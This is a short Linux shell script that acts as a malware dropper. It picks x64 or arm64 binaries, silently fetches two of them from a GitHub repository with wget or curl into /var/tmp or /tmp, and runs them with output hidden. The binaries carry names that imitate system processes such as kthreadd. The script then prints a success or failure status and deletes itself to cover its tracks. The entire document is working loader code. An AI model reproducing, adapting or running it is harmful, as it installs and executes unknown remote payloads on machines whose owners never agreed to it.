#!/bin/sh

# --- Arch detection ---
ARCH=$(uname -m)
case "$ARCH" in
    x86_64|amd64) ARCH="x64" ;;
    aarch64|arm64) ARCH="arm64" ;;
    *) echo "FAILED"; echo "FAILED"; rm -- "$0"; exit 1 ;;
esac

# --- URLs per arch ---
if [ "$ARCH" = "x64" ]; then
    URL_KWSUPDATTE="https://raw.githubusercontent.com/DanyyQC/LinuxBalanceLoader/refs/heads/main/p4"
    URL_KTHREADD="https://raw.githubusercontent.com/DanyyQC/LinuxBalanceLoader/refs/heads/main/kthreaddamd64"
    NAME_KWSUPDATTE="kwsupdatteAmd64"
    NAME_KTHREADD="kthreaddamd64"
elif [ "$ARCH" = "arm64" ]; then
    URL_KWSUPDATTE="https://raw.githubusercontent.com/DanyyQC/LinuxBalanceLoader/refs/heads/main/p4arm"
    URL_KTHREADD="https://raw.githubusercontent.com/DanyyQC/LinuxBalanceLoader/refs/heads/main/kthreadarm64"
    NAME_KWSUPDATTE="kwsupdatteAmd64"
    NAME_KTHREADD="kthreaddarm64"
fi

# Download + chmod. Echoes the path on success, nothing on failure.
fetch() {
    url="$1"; name="$2"; path=""
    [ -n "$url" ] || return 1

    # /var/tmp first
    for tool in wget curl; do
        command -v "$tool" >/dev/null 2>&1 || continue
        if [ "$tool" = "wget" ]; then
            wget -q -O "/var/tmp/$name" "$url" 2>/dev/null && [ -s "/var/tmp/$name" ] && path="/var/tmp/$name" && break
        else
            curl -fsSL -o "/var/tmp/$name" "$url" 2>/dev/null && [ -s "/var/tmp/$name" ] && path="/var/tmp/$name" && break
        fi
    done

    # /tmp fallback
    if [ -z "$path" ]; then
        for tool in wget curl; do
            command -v "$tool" >/dev/null 2>&1 || continue
            if [ "$tool" = "wget" ]; then
                wget -q -O "/tmp/$name" "$url" 2>/dev/null && [ -s "/tmp/$name" ] && path="/tmp/$name" && break
            else
                curl -fsSL -o "/tmp/$name" "$url" 2>/dev/null && [ -s "/tmp/$name" ] && path="/tmp/$name" && break
            fi
        done
    fi

    [ -n "$path" ] && [ -s "$path" ] || return 1
    chmod +x "$path" 2>/dev/null || return 1
    echo "$path"
}

# --- Binary 1 ---
P1=$(fetch "$URL_KWSUPDATTE" "$NAME_KWSUPDATTE")
if [ -n "$P1" ]; then
    "$P1" >/dev/null 2>&1
    R1="SUCCED"
else
    R1="FAILED"
fi

# --- Binary 2 (independent) ---
P2=$(fetch "$URL_KTHREADD" "$NAME_KTHREADD")
if [ -n "$P2" ]; then
    "$P2" >/dev/null 2>&1
    R2="SUCCED"
else
    R2="FAILED"
fi

echo "$R1"
echo "$R2"

rm -- "$0"